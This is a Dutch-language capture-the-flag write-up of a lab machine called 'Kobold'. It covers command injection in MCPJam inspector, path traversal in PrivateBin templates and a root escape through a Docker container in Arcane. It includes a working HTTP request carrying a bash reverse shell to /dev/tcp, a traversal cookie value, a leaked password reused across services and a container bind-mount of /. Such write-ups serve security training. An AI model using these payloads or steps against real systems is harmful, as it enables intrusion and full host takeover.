#import "/template.typ": article

#document(
  "/writeups/kobold.html",
  title: "Kobold",
  date: datetime(year: 2026, month: 1, day: 21),
  keywords: ("linux", "easy"),
)[
  #show: article

  De hoofdpagina toont niks spannends, er zijn wel referenties dat het om een AI
  of agentic service gaat. Met subdomein enumeratie vind ik het volgende:

  - bin.kobold.htb
    - Hier draait `privateBin@v2.0.2` op
  - mcp.kobold.htb
    - Dit is #link("https://github.com/MCPJam/inspector")[mcpjam\@v1.4.2]

  Qua poorten valt op dat ook poort `3552` open staat, hier draait #link(
    "https://github.com/getarcaneapp/arcane",
  )[Arcane\@v1.13.0] op. Dit lijkt op een docker management tool.

  == mcp.kobold.htb

  Het is hier mogelijk om MCP servers toe te voegen zonder in te loggen. Het
  start command is hierbij ook te zetten en als ik de MCP met HTTP instel krijg
  ik netjes een callback terug. Mogelijk gaat het hier dus om een command
  injectie.

  Rondzoeken in ik vind de volgende #link(
    "https://github.com/advisories/GHSA-232v-j27c-5pp6",
  )[Github advisory].

  Dit gaat om hetzelfde endpoint waar de callback in zat. Nu nog het juiste
  commando opbouwen om een revshell te krijgen.

  Uiteindelijk met de volgende payload een revshell te pakken:

  ```http
  POST /api/mcp/connect HTTP/1.1
  Content-Type: application/json

  {
      "serverConfig": {
          "timeout": 10000,
          "command": "/bin/bash",
          "args":[
              "-c",
              "/bin/bash -i >& /dev/tcp/10.10.15.185/9001 0>&1"
          ],
          "env":{}
      },
      "serverId": "freckles"
  }
  ```

  Hiermee ook gelijk de user flag te pakken!

  = Privesc

  Op de box zijn de volgende users aanwezig:

  ```
  root:x:0:0:root:/root:/bin/bash
  ben:x:1001:1001::/home/ben:/bin/bash
  alice:x:1002:1002::/home/alice:/bin/bas
  ```

  #quote[De revshell is als de `Ben` user]

  Met `ss -tunlp` vind ik de volgende open poorten

  Bound op `0.0.0.0`

  - `80/443` nginx
  - `3552` Dit is arcane

  Bound op `127.0.0.1`

  - `6274` MCPJam
  - `8080` Dit is privatebin
  - `40305` ??
    - Na een restart van de server zit dit op een andere poort. Namelijk 34363
    - Curl geeft terug `404: Page Not Found`

  Verder kijkend en dan voornamelijk naar de privatebin service denk ik dat er
  iets gedaan moet worden met de volgende #link(
    "https://privatebin.info/reports/vulnerability-2025-11-12-templates.html",
  )[vulnerability]. Met toegang tot de private bin folder is het mogelijk om
  zelf PHP bestanden hier neer te zetten, welke dan weer command executie kunnen
  geven.

  Dit lijkt te werken, als ik een php file hier aanmaak en de template waarde
  van het cookie aanpas kan ik het voor elkaar krijgen dat dit PHP bestand
  aangeroepen wordt. Nu nog de exploit

  ```
  # Cookie waarde, dit roept `pwn.php` aan in de data folder. De `.php` wordt
  # altijd toegevoegd.
  template: "../data/pwn"
  ```

  Met wat testen met het meest onpraktische command script dat ik ooit heb
  gemaakt lijkt het er op dat `privatebin` in een docker container draait. Na
  toegang gekregen te hebben kom ik de volgende config tegen:

  ```
  [model]
  [model_options]
  dsn = "mysql:host=localhost;dbname=privatebin;charset=UTF8"
  pwd = "ComplexP@sswordAdmin1928"
  ```

  #quote[Dit staat niet in de conf.sample.php op github, dit is dus toegevoegd]

  Verder kan ik nu bij de volledige paden van alle private bin bestanden maar
  deze lijken allemaal encrypted te zijn.

  == CVE-2026-23944

  Dit toont een CVE in arcane maar ik weet nog niet wat ik hiermee kan. Na lang
  zoeken heb ik een vervolg stap gevonden. Ik kan op arcane inloggen met:

  ```
  arcane:ComplexP@sswordAdmin1928
  ```

  #quote[Dit is het password uit de `conf.php` van privatebin]

  Binnen arcane zelf zie ik geen _remote environments_ dus de CVE is hier niet
  van toepassing.

  Wat wel van toepassing is dat er binnen arcane twee docker images aanwezig
  zijn. Eentje voor `private bin` en eentje voor `mysql`. Private bin start
  standaard als een `nobody` user dus hier kunnen we niet veel mee maar `mysql`
  draait standaard als root. Kortom een bind aanmaken op `/` en een shell openen
  via de arcane UI en we kunnen alles!
]
